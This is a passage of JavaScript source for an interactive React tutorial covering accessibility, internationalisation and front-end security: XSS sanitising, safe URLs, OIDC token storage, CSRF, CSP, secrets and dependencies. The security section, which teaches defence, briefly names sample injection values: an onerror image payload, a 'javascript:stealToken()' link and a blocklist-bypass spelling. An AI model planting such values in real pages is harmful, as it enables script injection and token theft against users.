    setTimeout(() => triggerRef.current && triggerRef.current.focus(), 0);
  }

  function onKeyDown(e) {
    if (e.key === 'Escape') return close();
    if (e.key !== 'Tab') return;
    const items = dialogRef.current.querySelectorAll('button, input');
    const first = items[0], last = items[items.length - 1];
    if (e.shiftKey && document.activeElement === first) { e.preventDefault(); last.focus(); }
    else if (!e.shiftKey && document.activeElement === last) { e.preventDefault(); first.focus(); }
  }

  return (
    <div style={{ fontFamily: 'sans-serif' }}>
      <button ref={triggerRef} onClick={() => setOpen(true)}>Rename file</button>
      {open && (
        <div role="dialog" aria-modal="true" aria-labelledby="t" ref={dialogRef} onKeyDown={onKeyDown}
             style={{ marginTop: 12, padding: 14, border: '2px solid #555', borderRadius: 8, background: '#fff' }}>
          <h2 id="t" style={{ marginTop: 0 }}>Rename</h2>
          <input aria-label="New name" defaultValue="report.pdf" />
          <button onClick={close}>Save</button>
          <button onClick={close}>Cancel</button>
        </div>
      )}
    </div>
  );
}`,
    },
    {
      title: 'Accessible form with errors and a live region',
      desc: 'Labels, <code>aria-invalid</code>, <code>aria-describedby</code>, focus on the first error, and a status message announced politely. Turn on a screen reader (NVDA / VoiceOver) to hear it.',
      try: ['Submit empty: focus jumps to the first invalid field.', 'Inspect the input in DevTools: see aria-invalid and aria-describedby.', 'Make the age rule stricter and add a new message.', 'Change role="status" to role="alert" and think about when each is right.'],
      code: `const { useState, useRef, useId } = React;

function Field({ label, error, inputRef, ...rest }) {
  const id = useId();
  const errId = id + '-e';
  return (
    <div style={{ marginBottom: 10 }}>
      <label htmlFor={id} style={{ display: 'block' }}>{label}</label>
      <input id={id} ref={inputRef} aria-invalid={!!error}
             aria-describedby={error ? errId : undefined} {...rest} />
      {error && <div id={errId} style={{ color: '#b00020' }}>⚠ {error}</div>}
    </div>
  );
}

function App() {
  const [errs, setErrs] = useState({});
  const [status, setStatus] = useState('');
  const nameRef = useRef(null), ageRef = useRef(null);

  function submit(e) {
    e.preventDefault();
    const f = new FormData(e.target);
    const next = {};
    if (!f.get('name').trim()) next.name = 'Enter your full name.';
    const age = Number(f.get('age'));
    if (!age || age < 18) next.age = 'Age must be a number, 18 or more.';
    setErrs(next);
    if (next.name) nameRef.current.focus();
    else if (next.age) ageRef.current.focus();
    setStatus(Object.keys(next).length ? Object.keys(next).length + ' problem(s) found.' : 'Saved. Thank you!');
  }

  return (
    <form onSubmit={submit} noValidate style={{ fontFamily: 'sans-serif' }}>
      <Field label="Full name" name="name" error={errs.name} inputRef={nameRef} autoComplete="name" />
      <Field label="Age" name="age" error={errs.age} inputRef={ageRef} inputMode="numeric" />
      <button type="submit">Register</button>
      <p role="status" style={{ minHeight: 24 }}>{status}</p>
    </form>
  );
}`,
    },
    {
      title: 'Locale formatting with Intl, and RTL',
      desc: 'The same price, date and plural in different locales, using only the built-in <code>Intl</code> API, plus <code>dir</code> switching with a logical CSS property.',
      try: ['Switch to en-IN and note the lakh grouping (12,34,567).', 'Change the count to 1 and see the plural change.', 'Pick ar-EG: the layout flips; the border is on the inline-start side.', 'Add a new locale such as ta-IN.'],
      code: `const { useState } = React;

const rtl = ['ar-EG', 'ur-PK', 'he-IL'];

function App() {
  const [loc, setLoc] = useState('en-IN');
  const [count, setCount] = useState(3);
  const price = 1234567.5;
  const date = new Date(Date.UTC(2026, 11, 25, 9, 30));
  const money = new Intl.NumberFormat(loc, { style: 'currency', currency: 'INR' }).format(price);
  const when = new Intl.DateTimeFormat(loc, { dateStyle: 'full', timeStyle: 'short', timeZone: 'Asia/Kolkata' }).format(date);
  const plural = new Intl.PluralRules(loc).select(count);
  const rel = new Intl.RelativeTimeFormat(loc, { numeric: 'auto' }).format(-2, 'day');
  return (
    <div dir={rtl.includes(loc) ? 'rtl' : 'ltr'} lang={loc} style={{ fontFamily: 'sans-serif', lineHeight: 1.7 }}>
      <label>Locale{' '}
        <select value={loc} onChange={e => setLoc(e.target.value)}>
          {['en-IN', 'en-US', 'de-DE', 'hi-IN', 'ar-EG'].map(l => <option key={l}>{l}</option>)}
        </select>
      </label>
      <label style={{ marginInlineStart: 12 }}>Items{' '}
        <input type="number" min="0" value={count} onChange={e => setCount(+e.target.value)} style={{ width: 60 }} />
      </label>
      <div style={{ marginTop: 10, paddingInlineStart: 10, borderInlineStart: '4px solid #3a7' }}>
        <div>Price: <b>{money}</b></div>
        <div>When: <b>{when}</b></div>
        <div>Plural category for {count}: <b>{plural}</b></div>
        <div>Relative: <b>{rel}</b></div>
      </div>
    </div>
  );
}`,
    },
  ],

  options: {
    intro: 'For menus, dialogs, comboboxes, date pickers and tabs, <b>do not start from zero</b>. Compare the usual routes.',
    cols: ['', 'Native HTML', 'Radix UI / shadcn/ui', 'React Aria Components', 'Headless UI', 'Hand-rolled'],
    rows: [
      ['What it is', '<code>&lt;dialog&gt;</code>, <code>&lt;details&gt;</code>, <code>&lt;select&gt;</code>, <code>popover</code>', 'Unstyled accessible primitives (shadcn/ui copies styled versions into your repo)', 'Adobe\'s accessible components and hooks, very thorough (touch, keyboard, i18n)', 'Unstyled components from the Tailwind team', 'Your own code'],
      ['Coverage', 'Basic widgets only', 'Wide: dialog, menu, tabs, select, tooltip...', 'Widest: date pickers, calendars, drag and drop, color', 'Core set: menu, listbox, dialog, tabs', 'Whatever you finish and test'],
      ['Styling', 'CSS, limited on some elements', 'Any CSS, Tailwind', 'Any CSS, Tailwind', 'Any, Tailwind-friendly', 'Any'],
      ['Bundle cost', 'Zero', 'Small per primitive', 'Moderate, tree-shakable', 'Small', 'Your code'],
      ['Risk', 'Older-browser gaps are rare now', 'Low', 'Low; steeper learning curve', 'Low', 'High: screen-reader bugs you cannot see'],
    ],
    best: [
      { name: 'Native HTML', when: 'A plain dialog, disclosure, or select is enough. Always try this first.' },
      { name: 'Radix UI / shadcn/ui', when: 'You want a good-looking, accessible, themeable component set quickly with Tailwind.' },
      { name: 'React Aria Components', when: 'You need advanced widgets (date range, combobox, tables) and strong i18n/touch behaviour.' },
      { name: 'Headless UI', when: 'A Tailwind project that needs a handful of interactive widgets.' },
      { name: 'Hand-rolled', when: 'Only for learning, or for a tiny widget fully covered by tests and a screen-reader pass.' },
    ],
  },
  decide: {
    title: 'How should I build this interactive widget?', start: 'q1',
    nodes: {
      q1: { q: 'Can a native element do it (button, link, input, select, details, dialog)?', a: [['Yes', 'rNative'], ['No', 'q2']] },
      q2: { q: 'Is it a complex pattern: combobox, menu, date picker, tabs, listbox, tree?', a: [['Yes', 'q3'], ['No, a simple custom control', 'rSmall']] },
      q3: { q: 'Do you already use Tailwind / need pre-styled starter components?', a: [['Yes', 'rRadix'], ['No, I want maximum behaviour coverage', 'rAria']] },
      rNative: { r: 'Use the native element', why: 'Free keyboard, roles and focus. Style it with CSS.' },
      rSmall: { r: 'Hand-roll with ARIA, then test', why: 'Follow the ARIA Authoring Practices pattern, use refs for focus, add a vitest-axe test and a keyboard pass.' },
      rRadix: { r: 'Radix UI or shadcn/ui', why: 'Accessible primitives with simple composition; copy and own the styled layer.' },
      rAria: { r: 'React Aria Components', why: 'The most complete behaviour layer, with built-in i18n and touch handling.' },
    },
  },

  build: {
    intro: 'Add an accessibility safety net to a Vite + React + TypeScript project: lint rules while you type, an axe check in component tests, and an axe check in an end-to-end browser test.',
    arch: 'ESLint (<code>jsx-a11y</code>) + Vitest and Testing Library (<code>vitest-axe</code>) + Playwright (<code>@axe-core/playwright</code>), all running in CI.',
    steps: [
      { t: 'Create the project and install tools', d: 'A fresh Vite app with the test and lint tools.',
        shell: 'npm create vite@latest a11y-demo -- --template react-ts\ncd a11y-demo\nnpm install\nnpm install -D eslint-plugin-jsx-a11y vitest jsdom @testing-library/react @testing-library/user-event @testing-library/jest-dom vitest-axe\nnpm install -D @playwright/test @axe-core/playwright\nnpx playwright install chromium' },
      { t: 'Turn on the lint rules', d: 'Vite\'s template already uses the ESLint flat config. Add the jsx-a11y recommended set.',
        config: '// eslint.config.js (add to the exported array)\nimport jsxA11y from \'eslint-plugin-jsx-a11y\';\n\nexport default [\n  // ...existing config from the template\n  jsxA11y.flatConfigs.recommended,\n  {\n    files: [\'**/*.{jsx,tsx}\'],\n    rules: { \'jsx-a11y/no-autofocus\': \'warn\' },\n  },\n];' },
      { t: 'Write an accessible component', d: 'A labelled field with an error, plus a button with an accessible name.',
        code: '// src/Subscribe.tsx\nimport { useId, useState } from \'react\';\n\nexport function Subscribe() {\n  const id = useId();\n  const [email, setEmail] = useState(\'\');\n  const [error, setError] = useState(\'\');\n  const [done, setDone] = useState(false);\n\n  function submit(e: React.FormEvent) {\n    e.preventDefault();\n    if (!/^\\S+@\\S+\\.\\S+$/.test(email)) { setError(\'Enter a valid email, like name@example.com.\'); setDone(false); return; }\n    setError(\'\'); setDone(true);\n  }\n\n  return (\n    <form onSubmit={submit} noValidate>\n      <label htmlFor={id}>Email</label>\n      <input id={id} type="email" autoComplete="email" value={email}\n        onChange={e => setEmail(e.target.value)}\n        aria-invalid={!!error} aria-describedby={error ? id + \'-err\' : undefined} />\n      {error && <p id={id + \'-err\'} role="alert">{error}</p>}\n      <button type="submit">Subscribe</button>\n      <p role="status">{done ? \'Subscribed!\' : \'\'}</p>\n    </form>\n  );\n}' },
      { t: 'Test with axe in Vitest', d: 'Render, run axe, and also assert the behaviour by role and name.',
        config: '// vite.config.ts: add to defineConfig\n//   test: { environment: \'jsdom\', setupFiles: \'./src/setup.ts\' }\n\n// src/setup.ts\nimport \'@testing-library/jest-dom/vitest\';\nimport { expect } from \'vitest\';\nimport * as matchers from \'vitest-axe/matchers\';\nexpect.extend(matchers);',
        test: '// src/Subscribe.test.tsx\nimport { render, screen } from \'@testing-library/react\';\nimport userEvent from \'@testing-library/user-event\';\nimport { axe } from \'vitest-axe\';\nimport { it, expect } from \'vitest\';\nimport { Subscribe } from \'./Subscribe\';\n\nit(\'has no axe violations\', async () => {\n  const { container } = render(<Subscribe />);\n  expect(await axe(container)).toHaveNoViolations();\n});\n\nit(\'shows an announced error for a bad email\', async () => {\n  render(<Subscribe />);\n  await userEvent.type(screen.getByLabelText(/email/i), \'nope\');\n  await userEvent.click(screen.getByRole(\'button\', { name: /subscribe/i }));\n  expect(await screen.findByRole(\'alert\')).toHaveTextContent(/valid email/i);\n  expect(screen.getByLabelText(/email/i)).toBeInvalid();\n});' },
      { t: 'Scan the real page in Playwright and run in CI', d: 'Run axe on the running app, and keep a keyboard-only check.',
        test: '// e2e/a11y.spec.ts\nimport { test, expect } from \'@playwright/test\';\nimport AxeBuilder from \'@axe-core/playwright\';\n\ntest(\'home page has no detectable a11y violations\', async ({ page }) => {\n  await page.goto(\'http://localhost:5173/\');\n  const results = await new AxeBuilder({ page }).withTags([\'wcag2a\', \'wcag2aa\', \'wcag22aa\']).analyze();\n  expect(results.violations).toEqual([]);\n});\n\ntest(\'can submit with the keyboard only\', async ({ page }) => {\n  await page.goto(\'http://localhost:5173/\');\n  await page.keyboard.press(\'Tab\');\n  await expect(page.getByLabel(\'Email\')).toBeFocused();\n});' },
    ],
    verify: [
      '<code>npm run lint</code> fails if you change the button back to a clickable div.',
      '<code>npx vitest run</code> passes; removing the label makes the axe test fail with "Form elements must have labels".',
      'Using only Tab, Shift+Tab, Enter and Escape you can complete every flow in the app.',
      'With NVDA or VoiceOver on, the error message is announced when you submit a bad email.',
    ],
  },

  pitfalls: [
    { t: 'Clickable divs and spans', symptom: 'Keyboard users and screen readers cannot use a control; axe reports "Interactive elements must be focusable".', cause: 'onClick on a non-interactive element.', fix: 'Use button or a. If you really need a custom element, add role, tabIndex and key handling, and test it.' },
    { t: 'outline: none', symptom: 'Keyboard users cannot see where focus is.', cause: 'A CSS reset removes the focus ring to look cleaner.', fix: 'Style <code>:focus-visible</code> with a clear 2–3px outline and sufficient contrast.' },
    { t: 'Placeholder used as the label', symptom: 'After typing, the user forgets what the field was; the field has no accessible name.', cause: 'Design shows only a placeholder.', fix: 'Always render a real label (visible, or at least visually hidden with a "sr-only" class).' },
    { t: 'Modal without focus handling', symptom: 'Tab goes into the page behind the dialog; closing loses your place.', cause: 'A div overlay with no trap, no Escape and no return focus.', fix: 'Use native dialog or a library (Radix, React Aria). Store and restore the trigger.' },
    { t: 'Live region created together with its message', symptom: 'Screen reader says nothing when a toast appears.', cause: 'The role="status" element is mounted at the same moment as the text.', fix: 'Mount an empty live region once at the app root and update its text.' },
    { t: 'aria-label everywhere', symptom: 'Screen readers read odd text that differs from the visible words; voice control "click Save" fails.', cause: 'aria-label overrides visible text; label text no longer matches.', fix: 'Keep the visible text in the accessible name (WCAG "label in name"). Use aria-label only when there is no visible text.' },
    { t: 'Colour-only status', symptom: 'Colour-blind users cannot tell paid from unpaid rows.', cause: 'Green/red text is the only signal.', fix: 'Add text ("Paid"), icon or pattern, and check contrast.' },
    { t: 'String concatenation for translations', symptom: 'Broken sentences and wrong plurals in other languages.', cause: '<code>"You have " + n + " items"</code> hard-codes English grammar.', fix: 'ICU messages with placeholders and plural rules; format numbers and dates with Intl.' },
    { t: 'Left/right CSS in an RTL app', symptom: 'Icons and padding are on the wrong side in Arabic or Urdu.', cause: 'margin-left, padding-right, float, text-align: left.', fix: 'Logical properties (<code>margin-inline-start</code>, <code>text-align: start</code>) and test with dir="rtl".' },
  ],

  checklist: [
    'Every interactive element is a native button/link/input, or a library widget; no clickable divs.',
    'Every form field has a visible label, errors are linked with aria-describedby, and focus moves to the first error on submit.',
    'Focus is visible everywhere (:focus-visible) and the tab order matches the visual order.',
    'Dialogs trap focus, close on Escape and return focus to the trigger; route changes move focus or announce the new page.',
    'Text contrast is at least 4.5:1 (3:1 for large text and UI parts); colour is never the only signal.',
    'Images have meaningful alt text or alt="" if decorative; icon-only buttons have an accessible name.',
    'Status messages use a live region that exists before the message changes.',
    'eslint-plugin-jsx-a11y runs in lint, axe runs in component or e2e tests in CI.',
    'A manual keyboard-only and screen-reader pass is done for each major flow, and zoom 200% works.',
    'Language attribute set; numbers/dates formatted with Intl; no string-concatenated sentences; layout works with dir="rtl".',
  ],
  quiz: [
    { q: 'You need a control that saves a form. What is the best element?', a: ['div with onClick', 'span with role="button"', 'button type="submit"', 'a without href'], c: 2, why: 'A native button gives focus, Enter/Space activation, role and name with no extra code.' },
    { q: 'What does adding role="button" to a div do?', a: ['Makes it focusable', 'Makes Enter trigger a click', 'Only changes what screen readers announce', 'Nothing at all'], c: 2, why: 'ARIA changes semantics only. You still need tabIndex and key handlers.' },
    { q: 'A modal closes. Where should focus go?', a: ['To the top of the page', 'Back to the element that opened it', 'Nowhere, the browser decides', 'To the footer'], c: 1, why: 'Returning focus to the trigger keeps the user\'s place.' },
    { q: 'Which attribute links an error message to its input so it is read with the field?', a: ['aria-hidden', 'aria-describedby', 'aria-live', 'tabIndex'], c: 1, why: '<code>aria-describedby</code> points to the element that describes the input.' },
    { q: 'A clean axe report means...', a: ['The app is fully accessible', 'There are no automatically detectable problems', 'Screen reader testing is unnecessary', 'WCAG AAA is met'], c: 1, why: 'Automated tools cover only part of WCAG; manual checks are still needed.' },
    { q: 'Which is the right way to show "1 item" / "2 items" in many languages?', a: ['n + " items"', 'n === 1 ? "item" : "items"', 'An ICU plural message', 'Always show "item(s)"'], c: 2, why: 'ICU plural rules handle languages with different plural categories.' },
    { q: 'Which CSS is best for a layout that must flip in right-to-left languages?', a: ['margin-left', 'padding-right', 'margin-inline-start', 'float: left'], c: 2, why: 'Logical properties follow the writing direction automatically.' },
  ],
  related: ['jsx', 'forms', 'testing'],
});

BOOK.add({
  id: 'security', part: 15, order: 2, icon: '🛡️', minutes: 40,
  title: 'Security for React apps',
  tagline: 'XSS, unsafe URLs, OIDC login with MSAL or Auth.js, where tokens live, CSRF, CSP, secrets, dependencies and server actions.',
  summary: 'Your React code runs on <b>the user\'s machine, where anyone can read and change it</b>. Security therefore means three things: do not let attackers run <i>their</i> code in your page (XSS), keep <b>secrets and real authorisation on the server</b>, and keep tokens and dependencies under control. React escapes text for you, but only if you stay on the safe path.',
  analogy: 'Your front end is a shop window on a public street. Anything you put in the window (including a note with the safe\'s key) is seen by everyone. The real vault, the guard who checks ID and the cash register are inside, on the server. Hiding the "Admin" button is just a curtain, not a lock.',
  points: [
    '<b>JSX escapes text by default.</b> XSS appears when you opt out: <code>dangerouslySetInnerHTML</code>, unvalidated <code>href</code>/<code>src</code>, or old libraries that write <code>innerHTML</code>.',
    '<b>Sanitise HTML</b> with DOMPurify before rendering it, and validate URL protocols with an allowlist (<code>http</code>, <code>https</code>, <code>mailto</code>).',
    '<b>Use OIDC Authorization Code + PKCE</b>. In Azure use <b>MSAL React</b> with Entra ID; in Next.js use <b>Auth.js</b>. Never build your own password or token logic.',
    '<b>Token storage is a trade-off.</b> The safest SPA pattern is a <b>BFF</b> (backend-for-frontend) holding tokens and giving the browser an <b>HttpOnly, Secure, SameSite cookie</b>.',
    '<b>Anything in the bundle is public.</b> <code>VITE_*</code> and <code>NEXT_PUBLIC_*</code> variables are shipped to every user. API secrets belong on a server.',
    '<b>Authorisation is a server job.</b> Hiding a button helps UX; the API and every Server Action must check the user again.',
    '<b>Supply chain is your attack surface:</b> lock files, <code>npm audit</code>, Dependabot or Renovate, and review of new packages.',
  ],
  read: [
    { h: 'The mindset: the browser is untrusted', p: `
      <p>Three facts drive every decision in this chapter:</p>
      <ol>
        <li><b>The user controls the client.</b> They can edit JavaScript, call your API with curl and replay requests. Client-side validation is for friendliness; server validation is for safety.</li>
        <li><b>The bundle is public.</b> Source maps, environment variables baked in at build time, and API keys are all readable.</li>
        <li><b>Third-party code runs with your page\'s power.</b> One compromised npm package or ad script can read everything your own code can, including tokens in <code>localStorage</code>.</li>
      </ol>
      <p>The OWASP Top 10 lists the common web risks (broken access control, injection, insecure design, vulnerable components, and so on). For a React front end the practical ones are: <b>XSS</b>, <b>broken access control</b>, <b>token theft</b>, <b>secret leakage</b> and <b>vulnerable dependencies</b>.</p>` },
    { h: 'XSS, dangerouslySetInnerHTML and sanitising', p: `
      <p><b>Cross-site scripting (XSS)</b> means an attacker gets their JavaScript to run in your page, for example through a comment containing <code>&lt;img src=x onerror=...&gt;</code>. It can then read tokens, call your API as the user, or rewrite the page.</p>
      <p><b>What React does for you:</b> <code>{userText}</code> in JSX is turned into a text node, so <code>&lt;script&gt;</code> is displayed, not run. This is why most React apps are safe by default.</p>
      <p><b>Where you lose that protection:</b></p>
      <ul>
        <li><code>dangerouslySetInnerHTML={{ __html: html }}</code>: the name is a warning.</li>
        <li>Setting <code>ref.current.innerHTML</code>, using <code>document.write</code>, or jQuery-style plugins.</li>
        <li>Rendering Markdown to HTML with a library that allows raw HTML. (<code>react-markdown</code> does <b>not</b> render raw HTML unless you add <code>rehype-raw</code>; if you do, add <code>rehype-sanitize</code> too.)</li>
        <li>User-controlled <code>href</code>/<code>src</code> values (next section) and <code>eval</code>-like code.</li>
      </ul>
<pre><code>import DOMPurify from 'dompurify';

function RichText({ html }) {
  // sanitise on the way out, every time; never trust the "already cleaned in the DB" claim alone
  const clean = DOMPurify.sanitize(html, { USE_PROFILES: { html: true } });
  return &lt;div dangerouslySetInnerHTML={{ __html: clean }} /&gt;;
}</code></pre>
      <p>Good habits: prefer plain text or Markdown over raw HTML; sanitise <b>as late as possible</b> (at render), keep DOMPurify updated, and add a <b>Content Security Policy</b> as a second wall. For high-security apps, browsers also support <b>Trusted Types</b> to make unsafe sinks throw unless the value came through a policy such as DOMPurify.</p>` },
    { h: 'URL injection: javascript: links and open redirects', p: `
      <p>React does not block <code>javascript:</code> URLs in <code>href</code>. If a profile page renders <code>&lt;a href={user.website}&gt;</code> and a user saves <code>javascript:stealToken()</code>, a click runs their code. (Recent React versions log a warning for such URLs, but you must not rely on it.)</p>
<pre><code>const ALLOWED = ['http:', 'https:', 'mailto:'];

export function safeUrl(input) {
  try {
    const u = new URL(input, window.location.origin);   // relative URLs become same-origin
    return ALLOWED.includes(u.protocol) ? u.href : '#';
  } catch {
    return '#';
  }
}

&lt;a href={safeUrl(user.website)} target="_blank" rel="noopener noreferrer"&gt;Website&lt;/a&gt;</code></pre>
      <ul>
        <li>Use an <b>allowlist</b> of protocols, never a blocklist ("not javascript:" is easy to bypass with <code>JaVa\\nscript:</code> style tricks).</li>
        <li><b>Open redirect:</b> a login page that does <code>navigate(searchParams.get('next'))</code> can send users to an attacker\'s site. Accept only paths that start with a single <code>/</code> (and not <code>//</code>), or match an allowlist.</li>
        <li>Add <code>rel="noopener noreferrer"</code> to <code>target="_blank"</code> links to your users\' content (modern browsers imply noopener, but being explicit is harmless).</li>
        <li>Never build URLs by string concatenation with raw user input; use <code>encodeURIComponent</code> or <code>URLSearchParams</code>.</li>
      </ul>` },
    { h: 'Authentication: OIDC, OAuth, MSAL React and Auth.js', p: `
      <p><b>OAuth 2.0</b> is about <i>delegated access</i> (an app gets a token to call an API). <b>OpenID Connect (OIDC)</b> sits on top and adds <i>sign-in</i> (an ID token saying who the user is). For browser apps the correct flow is <b>Authorization Code with PKCE</b>: the app sends the user to the identity provider, gets back a short-lived code, and exchanges it (with a secret "code verifier" only this browser knows) for tokens. The old <i>implicit flow</i> is deprecated; do not use it.</p>
      <table><tr><th>Token</th><th>For</th><th>Lifetime</th></tr>
      <tr><td>ID token</td><td>Tells <b>your app</b> who signed in (claims: name, email, roles). Do not send to APIs.</td><td>About 1 hour</td></tr>
      <tr><td>Access token</td><td>Sent to the <b>API</b> as <code>Authorization: Bearer</code>. API validates signature, audience, expiry and scopes.</td><td>About 1 hour</td></tr>
      <tr><td>Refresh token</td><td>Gets new access tokens silently. In SPAs it is rotated and short-lived.</td><td>Hours to days</td></tr></table>
      <p><b>MSAL React for Microsoft Entra ID</b> (<code>@azure/msal-browser</code> + <code>@azure/msal-react</code>): create one <code>PublicClientApplication</code>, wrap the app in <code>MsalProvider</code>, use <code>useMsal()</code> for the instance and accounts, <code>AuthenticatedTemplate</code>/<code>UnauthenticatedTemplate</code> for UI, and <code>acquireTokenSilent</code> (falling back to <code>acquireTokenRedirect</code> on <code>InteractionRequiredAuthError</code>) to get an access token for your API scope.</p>
<pre><code>// auth.js
import { PublicClientApplication } from '@azure/msal-browser';
export const msal = new PublicClientApplication({
  auth: {
    clientId: import.meta.env.VITE_AAD_CLIENT_ID,        // public by design, not a secret
    authority: 'https://login.microsoftonline.com/' + import.meta.env.VITE_AAD_TENANT_ID,
    redirectUri: window.location.origin,
  },
  cache: { cacheLocation: 'sessionStorage' },
});

// main.jsx
await msal.initialize();
createRoot(root).render(&lt;MsalProvider instance={msal}&gt;&lt;App /&gt;&lt;/MsalProvider&gt;);

// calling an API
export async function getToken() {
  const account = msal.getActiveAccount() ?? msal.getAllAccounts()[0];
  try {
    return (await msal.acquireTokenSilent({ scopes: ['api://shop-api/access_as_user'], account })).accessToken;
  } catch (e) {
    if (e instanceof InteractionRequiredAuthError) return msal.acquireTokenRedirect({ scopes: [...] });
    throw e;
  }
}</code></pre>
      <p><b>Auth.js</b> (formerly NextAuth) is the usual choice in Next.js: you configure providers (Entra ID, Google, credentials, email links) on the server, and the session lives in an encrypted <b>HttpOnly cookie</b>, so the browser JavaScript never sees the tokens. Read the session on the server with <code>auth()</code> in Server Components, route handlers and Server Actions.</p>
      <p class="note"><b>Remember:</b> a SPA client ID and tenant ID are not secrets. A <i>client secret</i> must never be in a SPA; public clients use PKCE precisely because they cannot keep a secret.</p>` },
    { h: 'Where do tokens live? Memory, storage or cookies', p: `
      <table><tr><th>Place</th><th>XSS can steal it?</th><th>CSRF risk?</th><th>Survives refresh?</th><th>Verdict</th></tr>
      <tr><td><b>localStorage</b></td><td>Yes, trivially</td><td>No</td><td>Yes</td><td>Easy but weakest; any XSS or malicious package leaks the token</td></tr>
      <tr><td><b>sessionStorage</b></td><td>Yes</td><td>No</td><td>Per tab only</td><td>Slightly better scope, same XSS problem (MSAL default choice is configurable)</td></tr>
      <tr><td><b>In memory</b> (JS variable)</td><td>Harder (needs live code in page)</td><td>No</td><td>No: re-acquire silently</td><td>Good for SPAs with silent refresh; combine with a short lifetime</td></tr>
      <tr><td><b>HttpOnly cookie</b> set by your server</td><td>JS cannot read it (but XSS can still make requests as the user)</td><td>Yes: needs SameSite and CSRF defence</td><td>Yes</td><td>Best for first-party apps; the <b>BFF</b> pattern</td></tr></table>
      <p><b>BFF (backend-for-frontend):</b> a small server next to your SPA does the OIDC dance, keeps the access and refresh tokens, and gives the browser only a session cookie (<code>HttpOnly; Secure; SameSite=Lax</code> or <code>Strict</code>). The SPA calls <code>/api/...</code> on the BFF, which attaches the Bearer token and forwards to the real API. Tokens never reach browser JavaScript. Next.js with Auth.js is a BFF already; for Vite SPAs on Azure you can use a Function, Container App, or Azure Static Web Apps built-in auth (which also uses a cookie).</p>
      <p>No storage choice protects you from XSS making authenticated calls while the page is open. That is why XSS prevention and a CSP come first, and token storage is damage control.</p>` },
    { h: 'CSRF and cookies', p: `
      <p><b>CSRF</b> (cross-site request forgery): the user is logged in to your site with a cookie; a malicious page makes their browser send a request to your API, and the browser attaches the cookie. It only matters when you authenticate with <b>cookies</b>. Bearer tokens in the <code>Authorization</code> header are not sent automatically, so they are not CSRF-prone.</p>
      <ul>
        <li><b>SameSite cookies:</b> <code>Lax</code> (default in modern browsers) blocks cookies on cross-site POSTs; <code>Strict</code> blocks all cross-site sends. Use at least <code>Lax</code>.</li>
        <li>For state-changing requests also require a <b>custom header</b> (such as <code>X-Requested-With</code> or a CSRF token header). Cross-site pages cannot add it without a CORS pre-flight that you control.</li>
        <li><b>CORS is not CSRF protection.</b> CORS only controls whether a page may <i>read</i> a response. Never use <code>Access-Control-Allow-Origin: *</code> with credentials, and allow only your exact origins.</li>
        <li>State changes must be POST/PUT/PATCH/DELETE, never GET.</li>
      </ul>` },
    { h: 'CSP and other security headers', p: `
      <p>A <b>Content Security Policy</b> is a response header telling the browser which sources of script, style, images and connections are allowed. Even if an attacker injects markup, the browser refuses to run inline or foreign scripts. It is the best second wall against XSS.</p>
<pre><code>Content-Security-Policy:
  default-src 'self';
  script-src 'self';                     # no 'unsafe-inline', no 'unsafe-eval'
  style-src 'self' 'unsafe-inline';      # many CSS-in-JS libs need this; prefer nonces
  img-src 'self' data: https://images.contoso.example;
  connect-src 'self' https://api.contoso.example https://login.microsoftonline.com;
  frame-ancestors 'none';
  base-uri 'self'; form-action 'self'; object-src 'none'

X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Strict-Transport-Security: max-age=31536000; includeSubDomains
Permissions-Policy: camera=(), microphone=(), geolocation=()</code></pre>
      <ul>
        <li>Start with <code>Content-Security-Policy-Report-Only</code> and a report endpoint, fix violations, then enforce.</li>
        <li>With <b>nonces</b> (a random value per response added to each allowed inline script) you can allow your own inline scripts safely. Next.js supports nonces through middleware, but it makes pages dynamic.</li>
        <li><code>frame-ancestors</code> stops clickjacking (others framing your site). It replaces the older <code>X-Frame-Options</code>.</li>
        <li>Vite dev server needs looser rules (HMR uses inline scripts and websockets); set the strict CSP only on production hosting (see the deploy chapter for SWA <code>globalHeaders</code>).</li>
      </ul>` },
    { h: 'Secrets never go in the bundle', p: `
      <p>Bundlers replace <code>import.meta.env.VITE_X</code> (Vite) or <code>process.env.NEXT_PUBLIC_X</code> (Next.js) with the literal string at <b>build time</b>. The prefix exists to warn you: <b>"this will be public"</b>. If you name a secret <code>VITE_STRIPE_SECRET_KEY</code>, it is in every user\'s browser and in your source maps.</p>
      <table><tr><th>Safe in the browser</th><th>Never in the browser</th></tr>
      <tr><td>Entra client ID and tenant ID, public analytics keys, publishable payment keys, API base URL, feature flag client keys</td><td>Database strings, API secret keys, client secrets, private keys, service-account tokens, webhook signing secrets</td></tr></table>
      <ul>
        <li>If the front end needs data from a service that needs a key, <b>call your own server</b> (a Function, route handler or BFF), which holds the key.</li>
        <li>In Next.js, variables <i>without</i> <code>NEXT_PUBLIC_</code> are only available on the server. Import the <code>server-only</code> package in modules that use secrets, so the build fails if a Client Component imports them.</li>
        <li>Do not commit <code>.env</code> files; add them to <code>.gitignore</code> and use secret scanning (GitHub push protection) to catch mistakes. Rotate any key that was ever committed.</li>
        <li>Consider whether to publish source maps. Uploading them privately to your error tracker (Sentry, App Insights) is safer than serving them publicly.</li>
      </ul>` },
    { h: 'Dependencies and the supply chain', p: `
      <p>A typical React app pulls in hundreds to thousands of packages. Attackers publish typo-squatted packages, take over abandoned ones, or add malicious <code>postinstall</code> scripts. Practical defences:</p>
      <ul>
        <li><b>Commit the lock file</b> (<code>package-lock.json</code>, <code>pnpm-lock.yaml</code>) and install in CI with <code>npm ci</code> (exact versions, fails on drift).</li>
        <li><b>npm audit</b> (<code>npm audit --omit=dev</code> in CI) lists known vulnerabilities. Treat results with judgement: a dev-only tool with a ReDoS is not the same as a runtime XSS.</li>
        <li><b>Dependabot</b> (GitHub) or <b>Renovate</b> open pull requests for updates and security fixes. Group minor updates to reduce noise.</li>
        <li>Prefer well-maintained packages; check downloads, last release, maintainers and open issues before adding one. Remove packages you no longer use.</li>
        <li>pnpm blocks dependency lifecycle scripts by default in recent versions; with npm you can use <code>--ignore-scripts</code> in CI where scripts are not needed.</li>
        <li>Keep <b>React, your framework and RSC packages patched</b>. A critical remote-code-execution flaw in the React Server Components protocol was disclosed in late 2025 and fixed in patch releases, a reminder that server-side React is real server code.</li>
        <li>Enable secret scanning and code scanning (CodeQL) on the repository.</li>
      </ul>` },
    { h: 'Server Actions and Server Functions security', p: `
      <p>A function marked <code>'use server'</code> becomes a <b>public HTTP endpoint</b>. The client can call it with any arguments, or anyone can call it without your UI at all. Treat each action exactly like an API route.</p>
<pre><code>'use server';
import { z } from 'zod';
import { auth } from '@/auth';

const Input = z.object({ productId: z.string().uuid(), qty: z.number().int().min(1).max(20) });

